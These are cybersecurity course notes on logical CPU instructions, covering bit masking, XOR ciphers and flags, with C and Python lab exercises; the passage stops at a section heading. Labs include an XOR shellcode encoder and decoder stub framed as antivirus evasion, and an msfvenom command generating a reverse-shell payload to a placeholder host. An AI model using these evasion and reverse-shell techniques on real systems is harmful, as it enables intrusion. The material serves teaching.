# Logical Instructions in Computer Architecture

### Comprehensive Notes — Cybersecurity Student Edition

> **Course:** Computer Architecture | **Department:** Cybersecurity
> **Source:** Gate Smashers Lecture Transcript — "Logical Instructions"
> **Perspective:** Theory + Security Implications + Practical Lab Exercises

---

## Table of Contents

1. [Introduction — Logical Instructions Overview](#1-introduction--logical-instructions-overview)
2. [Complement (NOT / One's Complement)](#2-complement-not--ones-complement)
3. [CLEAR Instruction](#3-clear-instruction)
4. [AND Instruction](#4-and-instruction)
5. [OR Instruction](#5-or-instruction)
6. [XOR Instruction](#6-xor-instruction)
7. [Carry Flag Instructions (CLC, STC, CMC)](#7-carry-flag-instructions-clc-stc-cmc)
8. [Interrupt Enable / Disable (STI / CLI)](#8-interrupt-enable--disable-sti--cli)
9. [Bit Manipulation Patterns](#9-bit-manipulation-patterns)
10. [Cybersecurity Perspective: Logical Operations as Security Primitives](#10-cybersecurity-perspective-logical-operations-as-security-primitives)
11. [Attack Techniques Using Logical Operations](#11-attack-techniques-using-logical-operations)
12. [Practical Lab Exercises](#12-practical-lab-exercises)
13. [Metasploitable2 Correlation](#13-metasploitable2-correlation)
14. [Web Application Parallels](#14-web-application-parallels)
15. [Tools Reference](#15-tools-reference)
16. [Quick Reference Summary](#16-quick-reference-summary)

---

## 1. Introduction — Logical Instructions Overview

Logical instructions operate directly on **individual bits** of data — the lowest level of computation. They form the foundation of:

- Cryptographic algorithms (AES, SHA, XOR ciphers)
- Network operations (subnet masking, IP calculation)
- Permission systems (Unix file permissions, capability flags)
- Obfuscation and anti-analysis techniques used by malware

```
Data Manipulation Instructions
├── Arithmetic Instructions     (previous lecture)
│
├── Logical Instructions        ← THIS LECTURE
│   ├── NOT  (Complement)
│   ├── CLR  (Clear)
│   ├── AND
│   ├── OR
│   ├── XOR
│   ├── CLC  (Clear Carry)
│   ├── STC  (Set Carry)
│   ├── CMC  (Complement Carry)
│   ├── STI  (Enable Interrupt)
│   └── CLI  (Disable Interrupt)
│
└── Shift Instructions          (next lecture)
    ├── SHL, SHR (Logical Shift)
    └── ROL, ROR (Rotate)
```

### Truth Table Reference

| A   | B   | AND | OR  | XOR | NOT A |
| --- | --- | --- | --- | --- | ----- |
| 0   | 0   | 0   | 0   | 0   | 1     |
| 0   | 1   | 0   | 1   | 1   | 1     |
| 1   | 0   | 0   | 1   | 1   | 0     |
| 1   | 1   | 1   | 1   | 0   | 0     |

---

## 2. Complement (NOT / One's Complement)

### What It Does

Inverts every bit: 0 → 1, 1 → 0

```
Input:   0 1 0 1 1 0 1 0
NOT:     1 0 1 0 0 1 0 1
```

### Assembly

```asm
NOT EAX          ; flip all bits of EAX
NOT BYTE [mem]   ; flip all bits at memory location
```

### Implementing NOT via XOR

As the lecture explains, NOT can be implemented using XOR with all 1s:

```
Data:    0 1 0 1
XOR 1s:  1 1 1 1
─────────────────
Result:  1 0 1 0   ← same as NOT!

Why? XOR truth table with 1:
  0 XOR 1 = 1   (flips 0 to 1)
  1 XOR 1 = 0   (flips 1 to 0)
```

This is why **XOR with 0xFF** is the same as a bitwise NOT on a byte.

### NOT vs Two's Complement Negation

```
NOT x    = ~x           (one's complement — just flip bits)
NEG x    = ~x + 1       (two's complement — flip bits AND add 1)

Example with x = 5 (0000 0101):
  NOT: 1111 1010 = -6 (signed) or 250 (unsigned)
  NEG: 1111 1011 = -5 (signed two's complement)
```

---

## 3. CLEAR Instruction

### What It Does

Sets all bits to 0. Zeroes out a register or memory location.

```
Before CLR: 1 0 1 1 0 1 0 1
After  CLR: 0 0 0 0 0 0 0 0
```

### Assembly / Hardware

```asm
; No single CLR in x86, but common idioms:
XOR EAX, EAX    ; fastest way to zero a register (EAX XOR EAX = 0)
MOV EAX, 0      ; alternative but slightly longer encoding
AND EAX, 0      ; works but wasteful

; For flip-flop registers in hardware:
; CLR pin directly resets all flip-flops to 0 on next clock edge
```

### Why XOR reg, reg is preferred to MOV reg, 0

```
MOV EAX, 0      encodes as: B8 00 00 00 00  (5 bytes)
XOR EAX, EAX    encodes as: 33 C0           (2 bytes)

Shorter = less instruction cache pressure = faster in tight loops
```

> **Security relevance:** Clearing registers and memory after use is critical for security — sensitive data (keys, passwords) should be explicitly zeroed before a buffer is freed or a function returns. Failure to do so causes **residual data exposure**.

---

## 4. AND Instruction

### What It Does

Result is 1 only when BOTH input bits are 1. All other combinations → 0.

```
  1 0 1 1 0 1 1 0
AND
  1 1 1 1 0 0 1 0
= 1 0 1 1 0 0 1 0
```

### Assembly

```asm
AND EAX, EBX        ; EAX = EAX AND EBX
AND EAX, 0xFF       ; keep only lowest 8 bits (mask upper bits to 0)
AND EAX, EAX        ; doesn't change EAX, but sets ZF (test if zero!)
TEST EAX, EBX       ; AND without storing result — only sets flags
```

### The Two Key AND Properties

```
X AND 0 = 0    (anything ANDed with 0 → 0, forces bits off)
X AND 1 = X    (anything ANDed with 1 → unchanged, preserves bits)
```

### Core Uses of AND

#### 1. BIT MASKING — Isolating Specific Bits

```
Goal: Extract lower nibble (bits 3-0) from a byte

Data:         1 1 0 1 1 0 1 1   (0xDB)
Mask:         0 0 0 0 1 1 1 1   (0x0F)
AND:          0 0 0 0 1 0 1 1   (0x0B) ← lower 4 bits isolated!

Mask meaning:
  0 → "I don't care about this bit, force it to 0"
  1 → "I want to see this bit's real value"
```

#### 2. CLEARING SPECIFIC BITS

```
Goal: Clear bit 2 of a value

Data:         1 0 1 1 0 1 1 0
Mask:         1 1 1 1 1 0 1 1   (all 1s except bit 2)
AND:          1 0 1 1 0 0 1 0   ← bit 2 is now 0, rest unchanged
```

#### 3. EVEN/ODD CHECK (from the lecture)

```
Goal: Is the number even or odd?

Data:         1 0 1 0   (10 in decimal — even)
Mask:         0 0 0 1   (0x01 — check only LSB)
AND:          0 0 0 0   → ZF=1 → result is 0 → EVEN!

Data:         1 0 1 1   (11 in decimal — odd)
Mask:         0 0 0 1
AND:          0 0 0 1   → result is 1 → ODD!

Rule: If number AND 1 == 0 → even. If == 1 → odd.
```

#### 4. SUBNET MASKING (from the lecture)

```
IP Address:   192.168.1.100    = 11000000.10101000.00000001.01100100
Subnet Mask:  255.255.255.0    = 11111111.11111111.11111111.00000000
AND:          192.168.1.0      = 11000000.10101000.00000001.00000000
                                  ← Network ID (subnet address)!
```

---

## 5. OR Instruction

### What It Does

Result is 1 when AT LEAST ONE input bit is 1.

```
  1 0 1 0 0 1 1 0
OR
  0 1 1 0 1 0 1 1
= 1 1 1 0 1 1 1 1
```

### Assembly

```asm
OR EAX, EBX        ; EAX = EAX OR EBX
OR EAX, 0x01       ; set bit 0 of EAX to 1
OR EAX, EAX        ; doesn't change EAX, but sets SF/ZF
```

### The Two Key OR Properties

```
X OR 1 = 1    (anything ORed with 1 → 1, forces bits on)
X OR 0 = X    (anything ORed with 0 → unchanged, preserves bits)
```

### Core Uses of OR

#### 1. SETTING SPECIFIC BITS

```
Goal: Set bit 3 to 1

Data:         1 0 1 0 0 0 1 0
Mask:         0 0 0 0 1 0 0 0   (bit 3 = 1, rest = 0)
OR:           1 0 1 0 1 0 1 0   ← bit 3 is now set!
```

#### 2. COMBINING FLAGS / PERMISSIONS

```
Unix file permissions (chmod):
  READ    = 0b100 = 4
  WRITE   = 0b010 = 2
  EXECUTE = 0b001 = 1

  chmod 755 = READ|WRITE|EXECUTE for owner, READ|EXECUTE for group/others
            = 0b111 | 0b101 | 0b101

In C:
  int perms = READ | WRITE | EXECUTE;  // = 0b111 = 7
  int perms = READ | EXECUTE;          // = 0b101 = 5
```

#### 3. FORCING ALL BITS ON

```
Data:   any value
Mask:   1 1 1 1 1 1 1 1   (0xFF)
OR:     1 1 1 1 1 1 1 1   = 0xFF regardless of input

Use case: Set all bits in a flag register to 1
```

---

## 6. XOR Instruction

### What It Does

Result is 1 when inputs are DIFFERENT. Result is 0 when inputs are SAME.

```
  1 0 1 0 0 1 1 0
XOR
  1 1 0 0 1 0 1 1
= 0 1 1 0 1 1 0 1
```

### Assembly

```asm
XOR EAX, EBX       ; EAX = EAX XOR EBX
XOR EAX, EAX       ; EAX = 0   (fastest register clear)
XOR EAX, 0xFF      ; flip lower 8 bits of EAX (NOT lower byte)
```

### XOR Properties (Critically Important for Cryptography)

```
X XOR X = 0        (anything XORed with itself = 0)
X XOR 0 = X        (anything XORed with 0 = unchanged)
X XOR 1 = NOT X    (flip the bit)
(A XOR B) XOR B = A  ← REVERSIBLE! Key for encryption!

XOR is also:
  Commutative:   A XOR B = B XOR A
  Associative:   (A XOR B) XOR C = A XOR (B XOR C)
  Self-inverse:  A XOR B XOR B = A
```

### XOR as Modulo-2 Addition (from the lecture)

```
XOR is exactly addition in GF(2) (Galois Field of 2 elements):
  0 + 0 mod 2 = 0
  0 + 1 mod 2 = 1
  1 + 0 mod 2 = 1
  1 + 1 mod 2 = 0   ← same as XOR!

This is why XOR appears everywhere in:
  - Error detection (parity bits, CRC)
  - Error correction (Hamming codes, RAID-5)
  - Cryptography (stream ciphers, AES MixColumns)
  - Hash functions (SHA-2, SHA-3 use XOR internally)
```

### Core Uses of XOR

#### 1. COMPLEMENT / NOT (from the lecture)

```
Data:      0 1 0 1
XOR 1111:  1 1 1 1
Result:    1 0 1 0   ← all bits flipped = NOT
```

#### 2. SYMMETRIC ENCRYPTION (XOR cipher)

```
Plaintext:  0 1 0 0 1 0 0 0  ('H' = 0x48)
Key:        1 0 1 0 1 0 1 0
XOR:        1 1 1 0 0 0 1 0  (ciphertext = 0xE2)

Decrypt (same operation!):
Ciphertext: 1 1 1 0 0 0 1 0
Key:        1 0 1 0 1 0 1 0
XOR:        0 1 0 0 1 0 0 0  ('H' = 0x48) ← original!
```

#### 3. SWAP WITHOUT TEMP VARIABLE

```
Goal: Swap A and B without using a third variable

A = A XOR B
B = A XOR B   (= (A XOR B) XOR B = A)
A = A XOR B   (= (A XOR B) XOR A = B)

Result: A and B are swapped!
Used in tight embedded code and obfuscated malware.
```

#### 4. PARITY COMPUTATION

```
Count 1-bits and XOR them:
  1011 0110:  1 XOR 0 XOR 1 XOR 1 XOR 0 XOR 1 XOR 1 XOR 0 = 1 (odd parity)

RAID-5 uses XOR parity across drives:
  Drive1 XOR Drive2 XOR Drive3 = Parity Drive
  If any one drive fails, its data = XOR of remaining drives
```

---

## 7. Carry Flag Instructions (CLC, STC, CMC)

As the lecture covers, these instructions directly manipulate the CF bit in EFLAGS:

```
CLC — Clear Carry:       CF = 0
STC — Set Carry:         CF = 1
CMC — Complement Carry:  CF = NOT CF
```

### Why This Matters

**Use in two's complement negation (from lecture):**

```
To negate a number using NOT + ADC:
  NOT EAX          ; one's complement
  STC              ; set CF = 1
  ADC EAX, 0       ; EAX = EAX + 0 + CF (= EAX + 1) → two's complement!

This is equivalent to NEG EAX.
```

**Use in multi-precision arithmetic:**

```
CLC              ; clear carry before starting
ADD low_word...  ; add lower halves (may set CF)
ADC high_word... ; add upper halves + carry
```

**Carry flag in the EFLAGS register:**

```
EFLAGS bit layout:
  Bit 0:  CF (Carry Flag)
  Bit 2:  PF (Parity Flag)
  Bit 4:  AF (Auxiliary Carry)
  Bit 6:  ZF (Zero Flag)
  Bit 7:  SF (Sign Flag)
  Bit 8:  TF (Trap Flag — single-step debugging!)
  Bit 9:  IF (Interrupt Flag — controls hardware interrupts)
  Bit 10: DF (Direction Flag — string operation direction)
  Bit 11: OF (Overflow Flag)
```

---

## 8. Interrupt Enable / Disable (STI / CLI)

### What Interrupts Are

An interrupt is a signal that causes the CPU to **stop** its current task and handle an urgent event.

```
Types of Interrupts:
┌────────────────────────────────────────────────────────┐
│                      INTERRUPTS                        │
│                                                        │
│  Hardware Interrupts (external)                        │
│  ├── Keyboard press → keyboard controller → CPU       │
│  ├── Mouse move → mouse controller → CPU              │
│  ├── Network packet arrives → NIC → CPU               │
│  └── Timer tick → timer chip → CPU                    │
│                                                        │
│  Software Interrupts (internal / programmatic)         │
│  ├── Division by zero (fault)                         │
│  ├── Page fault (memory not in RAM — load from disk)  │
│  ├── System calls (INT 0x80 / syscall instruction)    │
│  └── Breakpoints (INT 3 — used by debuggers!)         │
└────────────────────────────────────────────────────────┘
```

### The Interrupt Flag (IF)

The IF bit (bit 9 of EFLAGS) controls whether hardware interrupts are processed:

```
STI  — Set Interrupt (IF = 1):   CPU responds to hardware interrupts
CLI  — Clear Interrupt (IF = 0): CPU IGNORES hardware interrupts
```

### Assembly

```asm
CLI        ; disable interrupts (used in kernel critical sections)
           ; nothing can interrupt this code until STI

; ... critical atomic operation here ...

STI        ; re-enable interrupts
```

### Interrupt Vector Table (IVT) / IDT

```
When an interrupt fires:
  1. CPU checks IF flag (if CLI was called, hardware IRQs are ignored)
  2. CPU saves current state (registers + EIP) on stack
  3. CPU looks up Interrupt Descriptor Table (IDT) for handler address
  4. CPU jumps to the Interrupt Service Routine (ISR)
  5. ISR runs (keyboard driver, network driver, etc.)
  6. IRET instruction restores saved state and resumes original task

IDT entry format:
  ┌──────────────┬────────┬──────────────────────┐
  │ Handler addr │ Seg sel│ Type, DPL, P flags   │
  └──────────────┴────────┴──────────────────────┘
```

---

## 9. Bit Manipulation Patterns

Essential patterns used in both systems programming and security:

### Setting a Bit (OR)

```c
value |= (1 << n);    // set bit n to 1

// Example: set bit 3
// 1 << 3 = 0b00001000
// value |= 0b00001000 → bit 3 is now 1
```

### Clearing a Bit (AND with NOT)

```c
value &= ~(1 << n);   // clear bit n to 0

// Example: clear bit 3
// 1 << 3     = 0b00001000
// ~(1 << 3)  = 0b11110111
// value &= 0b11110111 → bit 3 is now 0
```

### Toggling a Bit (XOR)

```c
value ^= (1 << n);    // toggle bit n

// Example: toggle bit 3
// If bit 3 was 0 → becomes 1
// If bit 3 was 1 → becomes 0
```

### Checking a Bit (AND)

```c
if (value & (1 << n)) {   // is bit n set?
    // bit n is 1
} else {
    // bit n is 0
}
```

### Getting the LSB (even/odd check from lecture)

```c
int is_odd = value & 1;    // 1 if odd, 0 if even
```

---

## 10. Cybersecurity Perspective: Logical Operations as Security Primitives

> 🔐 **Core Insight:** XOR, AND, OR, and NOT are the building blocks of every cryptographic algorithm, every permission check, every network filter, and every piece of malware obfuscation. Mastering logical instructions means mastering the lowest layer of both defense and offense.

### How Logical Instructions Appear in Security

```
Operation  | Defensive Use                    | Offensive Use
───────────|──────────────────────────────────|──────────────────────────────
XOR        | Encryption (AES, stream ciphers) | XOR obfuscation in shellcode
XOR        | Checksums, parity, CRC           | Anti-disassembly techniques
AND        | Permission checking, masking      | Bypassing permission checks
AND        | Subnet masking in firewalls       | Network packet crafting
OR         | Setting permission flags          | Privilege escalation via flags
NOT        | One's complement in crypto        | Inverting checks/conditions
AND+OR     | ACL / flag manipulation           | Bit-flipping attacks on flags
CLR (XOR)  | Zeroing sensitive memory          | Clearing evidence in memory
CLI/STI    | Kernel critical sections          | Interrupt handler exploitation
```

---

## 11. Attack Techniques Using Logical Operations

### 11.1 XOR Obfuscation in Shellcode / Malware

Malware uses XOR to bypass signature-based antivirus detection:

```python
# Original shellcode (detected by AV):
shellcode = b"\x31\xc0\x50\x68\x2f\x2f\x73\x68..."

# XOR encode with key 0xAA:
key = 0xAA
encoded = bytes([b ^ key for b in shellcode])
# encoded shellcode looks like random bytes — no signature match!

# Decoder stub prepended to shellcode (decodes at runtime):
# XOR each byte with 0xAA → original shellcode recovered → execute
```

**In assembly — the decoder loop:**

```asm
; XOR decoder stub
    mov ecx, shellcode_length
    mov esi, encoded_shellcode
decode_loop:
    xor byte [esi], 0xAA    ; XOR each byte with key
    inc esi
    loop decode_loop
    jmp encoded_shellcode   ; now decoded, jump and execute
```

### 11.2 Bit Flipping Attack (XOR on Encrypted Data)

If an attacker can flip bits in ciphertext encrypted with a **stream cipher or CBC mode**, the corresponding plaintext bits flip too (via XOR properties).

```
Encrypted CBC block:
  C[n] XOR decrypt(C[n+1]) = P[n+1]

If attacker flips bit k of C[n]:
  Bit k of P[n+1] is also flipped!

Example — CBC bit flip attack on a cookie:
  Original: "admin=false"  (encoded in ciphertext)
  Attacker flips specific bits in ciphertext
  After decryption: "admin=true"
  → Privilege escalation without knowing the key!
```

### 11.3 Permission Flag Bypass via AND/OR

Many security checks are implemented as flag checks:

```c
// VULNERABLE: flags checked with bitwise OR, but set with wrong mask
#define PERM_READ    0b001
#define PERM_WRITE   0b010
#define PERM_EXECUTE 0b100
#define PERM_ADMIN   0b1000

int user_perms = 0b0111;  // user has read+write+exec, but NOT admin

// Correct check:
if (user_perms & PERM_ADMIN) { /* allow admin action */ }   ← right

// BUGGY check (common mistake):
if (user_perms | PERM_ADMIN) { /* allow admin action */ }   ← WRONG!
// user_perms | 0b1000 is ALWAYS non-zero for any user!
// Every user passes this check!
```

### 11.4 Interrupt Handler Exploitation (CLI/STI Abuse)

In kernel exploitation:

```
Scenario: Vulnerable kernel driver disables interrupts (CLI)
          but then encounters a vulnerability before STI
          → System hangs if exploit is too aggressive
          → Attacker must account for interrupt window

More direct attack: overwrite the IDT (Interrupt Descriptor Table)
          → Redirect any interrupt (e.g., keyboard = INT 9) to shellcode
          → Every key press triggers attacker's kernel code!
```

### 11.5 Residual Data in Non-Cleared Registers

```c
// Vulnerable function: decrypts password but doesn't clear registers
int check_password(char *input) {
    char key[16];
    load_secret_key(key);           // key loaded into memory/registers
    int result = compare(input, key);
    // Function returns WITHOUT clearing 'key' from stack/registers!
    return result;
}

// After function returns:
// - Stack frame still contains key bytes
// - Registers may contain key fragments
// - A subsequent memory dump or Use-After-Free could read them!

// SECURE version:
    memset(key, 0, sizeof(key));    // zero memory (logical CLR)
    // OR use: explicit_bzero(key, sizeof(key));
    // because memset may be optimized away by compiler!
```

### 11.6 XOR Key Recovery from Memory

When malware XOR-encodes its payload with a simple key, the key can often be extracted:

```python
# If we have the original plaintext and ciphertext:
# key = plaintext XOR ciphertext   (XOR is self-inverse!)

plaintext   = b"\x00\x00\x00\x00"    # known plaintext (e.g., null bytes)
ciphertext  = b"\xAA\xAA\xAA\xAA"    # from memory dump
key         = bytes([p ^ c for p, c in zip(plaintext, ciphertext)])
print(f"Key: {key.hex()}")            # → 0xAA — key recovered!
```

---

## 12. Practical Lab Exercises

### Lab 1: Observing Logical Instructions in GDB

```bash
cat > logical_demo.c << 'EOF'
#include <stdio.h>
#include <stdint.h>

void print_binary(uint8_t n) {
    for (int i = 7; i >= 0; i--)
        printf("%d", (n >> i) & 1);
}

int main() {
    uint8_t a = 0b10110101;  // 181
    uint8_t b = 0b11001010;  // 202

    printf("a =      "); print_binary(a); printf(" (%d)\n", a);
    printf("b =      "); print_binary(b); printf(" (%d)\n", b);
    printf("NOT a =  "); print_binary(~a); printf(" (%d)\n", (uint8_t)(~a));
    printf("a AND b ="); print_binary(a & b); printf(" (%d)\n", a & b);
    printf("a OR  b ="); print_binary(a | b); printf(" (%d)\n", a | b);
    printf("a XOR b ="); print_binary(a ^ b); printf(" (%d)\n", a ^ b);

    // Even/odd check
    uint8_t num = 42;
    printf("\n%d is %s\n", num, (num & 1) ? "ODD" : "EVEN");
    num = 37;
    printf("%d is %s\n", num, (num & 1) ? "ODD" : "EVEN");

    // XOR swap
    uint8_t x = 100, y = 200;
    printf("\nBefore swap: x=%d y=%d\n", x, y);
    x ^= y; y ^= x; x ^= y;
    printf("After  swap: x=%d y=%d\n", x, y);

    return 0;
}
EOF

gcc -g -o logical_demo logical_demo.c
./logical_demo

# In GDB, observe the actual instructions:
gdb ./logical_demo
(gdb) disassemble main
# Look for: not, and, or, xor instructions in the output
(gdb) break main
(gdb) run
(gdb) stepi           # step one instruction
(gdb) info registers  # see all register values after each logical op
```

---

### Lab 2: XOR Cipher — Encrypt and Decrypt

```bash
cat > xor_cipher.c << 'EOF'
#include <stdio.h>
#include <string.h>
#include <stdint.h>

void xor_crypt(uint8_t *data, size_t len, uint8_t key) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key;
}

void hex_dump(const char *label, uint8_t *data, size_t len) {
    printf("%s: ", label);
    for (size_t i = 0; i < len; i++) printf("%02X ", data[i]);
    printf("\n");
}

int main() {
    uint8_t plaintext[] = "Hello, World! Secret message here.";
    size_t len = strlen((char*)plaintext);
    uint8_t key = 0x5A;

    printf("=== XOR Cipher Demo ===\n");
    printf("Plaintext:  %s\n", plaintext);
    hex_dump("Plain hex ", plaintext, len);

    // Encrypt
    xor_crypt(plaintext, len, key);
    printf("\nKey: 0x%02X\n", key);
    hex_dump("Encrypted ", plaintext, len);
    printf("Encrypted text looks like: ");
    for (size_t i = 0; i < len; i++)
        printf("%c", (plaintext[i] >= 32 && plaintext[i] < 127) ? plaintext[i] : '.');
    printf("\n");

    // Decrypt (same operation!)
    xor_crypt(plaintext, len, key);
    printf("\nDecrypted:  %s\n", plaintext);
    hex_dump("Decrypted ", plaintext, len);

    // Demonstrate key recovery with known plaintext
    printf("\n=== Known-Plaintext Key Recovery ===\n");
    uint8_t known_plain = 'H';        // We know first byte is 'H'
    uint8_t encrypted_byte = 0x12;    // Observed in ciphertext
    uint8_t recovered_key = known_plain ^ encrypted_byte;
    printf("Known plaintext byte: 0x%02X ('%c')\n", known_plain, known_plain);
    printf("Ciphertext byte:      0x%02X\n", encrypted_byte);
    printf("Recovered key:        0x%02X\n", recovered_key);

    return 0;
}
EOF

gcc -o xor_cipher xor_cipher.c
./xor_cipher
```

---

### Lab 3: Bit Masking — Permission System

```bash
cat > permissions.c << 'EOF'
#include <stdio.h>
#include <stdint.h>

// Permission flags (like Unix but simplified)
#define PERM_READ       (1 << 0)   // 0001
#define PERM_WRITE      (1 << 1)   // 0010
#define PERM_EXECUTE    (1 << 2)   // 0100
#define PERM_ADMIN      (1 << 3)   // 1000
#define PERM_NETWORK    (1 << 4)   // 10000

void print_perms(uint8_t perms) {
    printf("  READ:    %s\n", (perms & PERM_READ)    ? "YES" : "NO");
    printf("  WRITE:   %s\n", (perms & PERM_WRITE)   ? "YES" : "NO");
    printf("  EXEC:    %s\n", (perms & PERM_EXECUTE) ? "YES" : "NO");
    printf("  ADMIN:   %s\n", (perms & PERM_ADMIN)   ? "YES" : "NO");
    printf("  NETWORK: %s\n", (perms & PERM_NETWORK) ? "YES" : "NO");
}

int main() {
    uint8_t user_perms = PERM_READ | PERM_WRITE | PERM_EXECUTE;
    printf("=== User Permissions (initial) ===\n");
    print_perms(user_perms);

    // Grant network access (OR to set a bit)
    printf("\n=== After granting NETWORK ===\n");
    user_perms |= PERM_NETWORK;
    print_perms(user_perms);

    // Revoke write access (AND with NOT to clear a bit)
    printf("\n=== After revoking WRITE ===\n");
    user_perms &= ~PERM_WRITE;
    print_perms(user_perms);

    // Toggle EXECUTE (XOR to toggle)
    printf("\n=== After toggling EXECUTE ===\n");
    user_perms ^= PERM_EXECUTE;
    print_perms(user_perms);

    // Demonstrate the OR vs AND check bug:
    printf("\n=== SECURITY BUG DEMO: OR vs AND for checking ===\n");
    uint8_t normal_user = PERM_READ | PERM_WRITE;
    printf("Normal user perms: 0x%02X\n", normal_user);
    printf("Correct check  (AND): admin? %s\n",
           (normal_user & PERM_ADMIN) ? "YES (allowed)" : "NO (blocked)");
    printf("BUGGY check    (OR):  admin? %s  ← EVERYONE PASSES!\n",
           (normal_user | PERM_ADMIN) ? "YES (allowed)" : "NO (blocked)");

    return 0;
}
EOF

gcc -o permissions permissions.c
./permissions
```

---

### Lab 4: XOR Shellcode Encoder / Decoder

```bash
cat > xor_encoder.py << 'EOF'
#!/usr/bin/env python3
"""
XOR shellcode encoder — demonstrates how malware evades AV
Run on YOUR OWN system only for educational purposes
"""

# Example: simple NOP sled + exit(0) syscall (Linux x86_64)
# This is benign shellcode that just calls exit(0)
shellcode = bytes([
    0x90, 0x90, 0x90, 0x90,  # NOP sled
    0x48, 0x31, 0xff,         # xor rdi, rdi  (arg = 0)
    0x48, 0xc7, 0xc0, 0x3c,
    0x00, 0x00, 0x00,         # mov rax, 60   (exit syscall)
    0x0f, 0x05                # syscall
])

key = 0xBE

print("=== XOR Shellcode Encoder ===")
print(f"Original shellcode ({len(shellcode)} bytes):")
print(" ".join(f"\\x{b:02x}" for b in shellcode))

# Encode
encoded = bytes([b ^ key for b in shellcode])
print(f"\nXOR key: 0x{key:02X}")
print(f"Encoded shellcode ({len(encoded)} bytes):")
print(" ".join(f"\\x{b:02x}" for b in encoded))

# Verify decode
decoded = bytes([b ^ key for b in encoded])
print(f"\nDecoded correctly: {decoded == shellcode}")

# Show the decoder stub concept
print("\n=== Decoder Stub (Assembly concept) ===")
print(f"""
section .text
_start:
    ; Decoder stub - decodes the XOR'd shellcode at runtime
    mov rcx, {len(encoded)}     ; length of shellcode
    lea rsi, [encoded_sc]       ; pointer to encoded shellcode
decode_loop:
    xor byte [rsi], 0x{key:02X}  ; XOR each byte with key
    inc rsi                     ; next byte
    loop decode_loop            ; repeat
    jmp encoded_sc              ; jump to now-decoded shellcode

encoded_sc:
    ; XOR-encoded shellcode bytes here...
""")

# Frequency analysis (shows how XOR changes byte distribution)
print("=== Byte Frequency Analysis ===")
from collections import Counter

orig_freq = Counter(shellcode)
enc_freq  = Counter(encoded)
print(f"Most common in original:  {orig_freq.most_common(3)}")
print(f"Most common in encoded:   {enc_freq.most_common(3)}")
print("(AV signatures look for high-frequency patterns in shellcode)")
EOF

python3 xor_encoder.py
```

---

### Lab 5: Subnet Masking with AND

```bash
cat > subnet_mask.c << 'EOF'
#include <stdio.h>
#include <stdint.h>
#include <arpa/inet.h>

void print_ip(uint32_t ip) {
    printf("%d.%d.%d.%d",
           (ip >> 24) & 0xFF, (ip >> 16) & 0xFF,
           (ip >> 8)  & 0xFF,  ip & 0xFF);
}

void print_binary_ip(uint32_t ip) {
    for (int i = 31; i >= 0; i--) {
        printf("%d", (ip >> i) & 1);
        if (i % 8 == 0 && i > 0) printf(".");
    }
}

int main() {
    // Simulate subnet calculation using AND (from the lecture!)
    uint32_t ip       = (192 << 24) | (168 << 16) | (10 << 8) | 50;  // 192.168.10.50
    uint32_t mask     = (255 << 24) | (255 << 16) | (255 << 8) | 0;  // 255.255.255.0
    uint32_t network  = ip & mask;   // AND operation — network ID
    uint32_t broadcast = network | (~mask);  // OR with inverted mask — broadcast

    printf("IP Address:        "); print_ip(ip); printf("\n");
    printf("Subnet Mask:       "); print_ip(mask); printf("\n");
    printf("Network (IP AND Mask): "); print_ip(network); printf("\n");
    printf("Broadcast (Net OR ~Mask): "); print_ip(broadcast); printf("\n");

    printf("\nBinary view:\n");
    printf("IP:      "); print_binary_ip(ip); printf("\n");
    printf("Mask:    "); print_binary_ip(mask); printf("\n");
    printf("Network: "); print_binary_ip(network); printf("\n");

    // Check if two IPs are in the same subnet
    uint32_t ip2 = (192 << 24) | (168 << 16) | (10 << 8) | 100;  // 192.168.10.100
    uint32_t ip3 = (192 << 24) | (168 << 16) | (20 << 8) | 50;   // 192.168.20.50

    printf("\n=== Same Subnet Check ===\n");
    printf("IP1 ("); print_ip(ip); printf(") and IP2 ("); print_ip(ip2);
    printf("): %s\n", ((ip & mask) == (ip2 & mask)) ? "SAME subnet" : "DIFFERENT subnet");

    printf("IP1 ("); print_ip(ip); printf(") and IP3 ("); print_ip(ip3);
    printf("): %s\n", ((ip & mask) == (ip3 & mask)) ? "SAME subnet" : "DIFFERENT subnet");

    return 0;
}
EOF

gcc -o subnet_mask subnet_mask.c
./subnet_mask
```

---

### Lab 6: Interrupt Behavior — Using INT3 (Debugger Trap)

```bash
cat > int3_demo.c << 'EOF'
#include <stdio.h>
#include <signal.h>
#include <stdlib.h>

// Signal handler for SIGTRAP (INT3 generates this)
void sigtrap_handler(int sig) {
    printf("[*] SIGTRAP caught! INT3 interrupt fired.\n");
    printf("[*] This is how debuggers set breakpoints:\n");
    printf("[*] They replace one byte of code with 0xCC (INT3)\n");
    printf("[*] When CPU executes it, SIGTRAP fires\n");
    printf("[*] Debugger catches the signal, restores original byte\n");
    exit(0);
}

int main() {
    signal(SIGTRAP, sigtrap_handler);

    printf("[*] Program running normally...\n");
    printf("[*] About to execute INT3 (0xCC) — software interrupt\n");
    printf("[*] This simulates a debugger breakpoint\n\n");

    // Execute INT3 instruction (software interrupt)
    __asm__("int3");

    printf("This line is never reached\n");
    return 0;
}
EOF

gcc -o int3_demo int3_demo.c
./int3_demo

# INT3 is also how anti-debugging techniques work:
# Malware checks if INT3 has been inserted into its code
# If yes, it knows it's being debugged and changes behavior
```

---

## 13. Metasploitable2 Correlation

### Logical Instructions in Real Exploits

#### 13.1 Shellcode XOR Decoding in Metasploit Payloads

```bash
msfconsole

# Generate a payload and see XOR encoding in action:
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<your_ip> LPORT=4444 \
         -e x86/xor_dynamic -f c -o payload.c

# View the generated C code:
cat payload.c
# You'll see XOR-encoded bytes and a decoder stub at the start!

# Common Metasploit encoders based on XOR:
# x86/xor_dynamic     - XOR with dynamic key
# x86/shikata_ga_nai  - polymorphic XOR additive feedback encoder
```

#### 13.2 Examining Payload Bytes

```bash
# After exploiting and getting a shell, examine running process memory:
ssh msfadmin@<target>

# Look at running process memory for patterns:
cat /proc/<pid>/maps       # memory regions
xxd /proc/<pid>/mem 2>/dev/null | head -50   # hex dump (limited access)

# Check for XOR patterns in binary files:
xxd /bin/bash | head -20
# Most bytes in real programs have varied patterns
# XOR-encoded shellcode often shows more uniform byte distribution
```

#### 13.3 Snort/Network Detection of XOR Patterns

```bash
# On Kali, run Wireshark while exploiting Metasploitable2
wireshark &

# In Wireshark, look at exploit traffic:
# The payload bytes you see in the network stream are often XOR-encoded
# This is what IDS/IPS systems try to detect

# Simple check: does the traffic contain many repeated bytes or patterns?
# XOR with fixed key creates detectable patterns
```

---

## 14. Web Application Parallels

### Logical Operations in Web Security

#### 14.1 Bitwise Permission Checks (Insecure Implementation)

